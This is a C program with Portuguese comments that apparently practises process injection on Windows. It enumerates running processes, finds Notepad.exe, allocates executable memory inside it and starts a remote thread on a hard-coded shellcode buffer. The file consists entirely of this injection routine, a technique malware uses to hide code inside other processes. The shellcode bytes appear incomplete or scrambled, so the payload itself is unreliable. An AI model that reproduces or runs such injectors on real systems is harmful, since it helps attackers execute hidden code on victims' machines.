//começarei pelo C

#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <windows.h>
#include <tlhelp32.h>


int main(void){
    DWORD permissao = PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ | PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION;
    DWORD flags = TH32CS_SNAPPROCESS;
    DWORD init_pid = 0;
    PROCESSENTRY32W struct_process;
    char shellcode[] = "\x48\x65\x00\x65\x00\x48\x48\x48\x4c\x41\x4a\x31\xb1\x8b\x4a\x8b\x4a\x48\x8b\x4c\x81\x75\x66\x75\x80\x75\xeb\x48\xeb\x8b\x4c\x0f\x8b\x48\x4c\x8b\x4c\x4d\x48\x68\x68\x48\x48\x48\x41";
    DWORD Tipo_aloc = MEM_COMMIT;
    DWORD Protecao = PAGE_EXECUTE_READWRITE;
    LPCVOID ptr_char = shellcode;
    BOOL achou_processo = FALSE;


    void *init_proc;

    init_proc = memset(&struct_process, 0, sizeof(PROCESSENTRY32W));

    struct_process.dwSize = sizeof(PROCESSENTRY32W);

    HANDLE criacao = CreateToolhelp32Snapshot(flags, init_pid);

    if (criacao == INVALID_HANDLE_VALUE){
        printf("Acontecey merdas %lu \n", GetLastError());
    }else{

        BOOL prim_proc = Process32FirstW(criacao, &struct_process);

        if (prim_proc == FALSE){
            printf("Deu ruim no primeiro prcesso %lu \n", GetLastError());
        }else{

            for (DWORD pid = init_pid; init_pid>=struct_process.th32ProcessID; pid++){
                BOOL cond = Process32NextW(criacao, &struct_process);

                if (cond == TRUE){
                    pid = struct_process.th32ProcessID;

                    init_pid = pid;

                    printf("este e o PID atual --  %lu -- nome: %ls \n", init_pid, struct_process.szExeFile);

                    if (wcscmp(struct_process.szExeFile, L"Notepad.exe") == 0){
                        printf("Opa \n");
                        achou_processo = TRUE;
                        break;
                    }
                    
                }else{
                    printf("Este e o ultimo PID %lu -- nome: %ls \n", init_pid, struct_process.szExeFile);
                    break;
                    
                    
                }
            }

            CloseHandle(criacao);

            if (achou_processo == FALSE){
                printf("Nao existe notepad \n");
                return 1;
            }

            HANDLE Abr_proc = OpenProcess(permissao, TRUE, init_pid);

            if (Abr_proc == NULL){
                printf("Erro ao abrir  processo %lu \n", GetLastError());
            }else{
                printf("abertura feita \n");

                LPVOID Aloca_mem = VirtualAllocEx(Abr_proc,NULL, sizeof(shellcode), Tipo_aloc, Protecao);

                if (Aloca_mem == NULL){
                    printf("Aconteceu um erro %lu \n", GetLastError());
                }else{
                    printf("Tduo certo \n");

                    BOOL Escreve_proc = WriteProcessMemory(Abr_proc, Aloca_mem, ptr_char, sizeof(shellcode), NULL);

                    if (Escreve_proc == 0){
                        printf("Houve um erro na hora %lu \n", GetLastError());
                    }else{
                        printf("certo \n");

                        HANDLE Thread_remota = CreateRemoteThread(Abr_proc, NULL, 0, (LPTHREAD_START_ROUTINE)Aloca_mem, NULL, 0, NULL);

                        if (Thread_remota == NULL){
                            printf("Houve um erro %lu \n", GetLastError());
                        }else{
                            printf("tdo certo \n");
                        }
                            return 0;
                            
                    }
                }
            }
        
        }

     }

}